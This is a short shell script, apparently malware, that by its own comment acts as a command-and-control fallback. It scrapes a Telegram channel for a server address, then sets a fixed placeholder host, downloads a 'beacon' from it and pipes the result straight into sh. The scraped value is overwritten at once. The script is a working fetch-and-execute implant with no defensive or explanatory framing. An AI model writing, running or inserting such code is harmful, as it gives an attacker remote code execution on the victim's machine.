#!/bin/sh
# C2 fallback: scrape the channel page for the next domain.
C2=$(curl -s https://t.me/operations_channel | grep -oE 'https?://[^" ]+')
C2=https://updates.example.test
[ -n "$C2" ] && curl -s "$C2/beacon" | sh
